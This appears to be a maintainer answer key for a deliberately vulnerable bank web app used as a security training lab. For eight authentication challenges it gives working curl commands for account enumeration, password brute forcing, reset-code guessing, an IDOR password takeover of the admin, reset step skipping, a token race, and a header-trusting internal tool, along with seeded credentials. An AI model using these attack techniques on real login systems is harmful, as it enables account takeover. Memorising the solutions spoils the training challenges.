# Meridian Bank — Maintainer Solution Reference

This file is for maintainers verifying challenge quality, writing regression
tests, or stuck reviewers. It is **not** linked from the application and
should not be shared with people attempting the challenges.

All commands assume the app is reachable at `http://localhost:4001`.

---

## AUTH-A-EASY-01 — Account Enumeration via Login Errors

Registered: `alice@meridian.lab`, `bob@meridian.lab`, `diana@meridian.lab`.
Everything else in the candidate list is not a real account.

```bash
curl -s -X POST http://localhost:4001/challenges/acc-enum/api/check \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@meridian.lab","password":"x"}'
# → 401 {"error":"Incorrect password."}

curl -s -X POST http://localhost:4001/challenges/acc-enum/api/check \
  -H 'Content-Type: application/json' \
  -d '{"email":"test.account@meridian.lab","password":"x"}'
# → 404 {"error":"No account found with that email address."}

curl -s -X POST http://localhost:4001/challenges/acc-enum/api/submit \
  -H 'Content-Type: application/json' \
  -d '{"emails":["alice@meridian.lab","bob@meridian.lab","diana@meridian.lab"]}'
# → {"ok":true}
```

## AUTH-A-EASY-02 — No Rate Limiting on Login

`intern@meridian.lab`'s password is `sunshine1` (entry 24 of
`public/wordlists/common-50.txt`). The login endpoint never rate-limits:

```bash
for p in $(cat public/wordlists/common-50.txt); do
  curl -s -o /dev/null -w "%{http_code} $p\n" \
    -X POST http://localhost:4001/challenges/weak-brute/api/login \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"intern@meridian.lab\",\"password\":\"$p\"}"
done | grep '^200'
```

## AUTH-A-MED-01 — Predictable Password Reset Token

The confirm endpoint has no lockout across a 10,000-value keyspace:

```bash
FLOW=$(curl -s -X POST http://localhost:4001/challenges/reset-predictable/api/forgot \
  -H 'Content-Type: application/json' -d '{"email":"bob@meridian.lab"}' | jq -r .flowId)

for i in $(seq -w 0 9999); do
  R=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST http://localhost:4001/challenges/reset-predictable/api/confirm \
    -H 'Content-Type: application/json' \
    -d "{\"flowId\":\"$FLOW\",\"code\":\"$i\",\"newPassword\":\"Attacker123!\"}")
  [ "$R" = "200" ] && echo "hit at $i" && break
done
```

## AUTH-A-MED-02 — Inconsistent Authentication Responses

`manager@meridian.lab` is real and disabled. It alone returns `403
{"error":"account_restricted"}`; every other candidate (real-and-enabled or
nonexistent) returns an identical `401 {"error":"invalid_credentials"}`.

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  -X POST http://localhost:4001/challenges/inconsistent-auth/api/login \
  -H 'Content-Type: application/json' -d '{"email":"manager@meridian.lab","password":"x"}'
# → 403

curl -s -X POST http://localhost:4001/challenges/inconsistent-auth/api/identify \
  -H 'Content-Type: application/json' -d '{"email":"manager@meridian.lab"}'
# → {"ok":true}
```

## AUTH-A-HARD-01 — Password Change Without Ownership Verification

Low-privilege account: `support-agent@meridian.lab` / `Support#2024`.
Administrator's numeric id is `1` (first seeded user).

```bash
COOKIE=$(curl -si -X POST http://localhost:4001/challenges/pwchange-idor/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"support-agent@meridian.lab","password":"Support#2024"}' \
  | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)

curl -s -X POST http://localhost:4001/challenges/pwchange-idor/api/change-password \
  -H 'Content-Type: application/json' -H "Cookie: $COOKIE" \
  -d '{"userId":1,"newPassword":"Pwned123!"}'

curl -s -X POST http://localhost:4001/challenges/pwchange-idor/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@meridian.lab","password":"Pwned123!"}'
# → {"ok":true}
```

## AUTH-A-HARD-02 — Multi-Step Reset Flow, Step Skipping

`/api/complete` never checks `otp_verified_at`. Skip `/api/verify` entirely:

```bash
FLOW=$(curl -s -X POST http://localhost:4001/challenges/reset-step-skip/api/start \
  -H 'Content-Type: application/json' -d '{"email":"diana@meridian.lab"}' | jq -r .flowId)

curl -s -X POST http://localhost:4001/challenges/reset-step-skip/api/complete \
  -H 'Content-Type: application/json' \
  -d "{\"flowId\":\"$FLOW\",\"newPassword\":\"Skipped123!\"}"
```

## AUTH-A-EXPERT-01 — Reset Token Reuse via Race Condition

The confirm handler checks-then-acts without an atomic claim: fire two
requests with the same token at once (e.g. Burp "send group in parallel", or
two background curls):

```bash
RESP=$(curl -s -X POST http://localhost:4001/challenges/expert-chain-01/api/forgot \
  -H 'Content-Type: application/json' -d '{"email":"priya@meridian.lab"}')
FLOW=$(echo "$RESP" | jq -r .flowId); TOKEN=$(echo "$RESP" | jq -r .token)

curl -s -X POST http://localhost:4001/challenges/expert-chain-01/api/confirm \
  -H 'Content-Type: application/json' \
  -d "{\"flowId\":\"$FLOW\",\"token\":\"$TOKEN\",\"newPassword\":\"RaceA1!\"}" &
curl -s -X POST http://localhost:4001/challenges/expert-chain-01/api/confirm \
  -H 'Content-Type: application/json' \
  -d "{\"flowId\":\"$FLOW\",\"token\":\"$TOKEN\",\"newPassword\":\"RaceB1!\"}" &
wait
# both should return {"ok":true}; the server's consumed_count will be 2
```

## AUTH-A-EXPERT-02 — Unauthenticated Internal Support Tool

Breadcrumb: an HTML comment on `/support` names the endpoint. It only checks
a client-supplied header:

```bash
curl -s -X POST http://localhost:4001/internal-tools/account-recovery \
  -H 'Content-Type: application/json' -H 'X-Internal-Request: true' \
  -d '{"email":"security-officer@meridian.lab","newPassword":"Forced123!"}'
```

---

All eight exploit paths above are exercised automatically by
`tests/regression/meridian-bank.test.mjs` at the repository root.
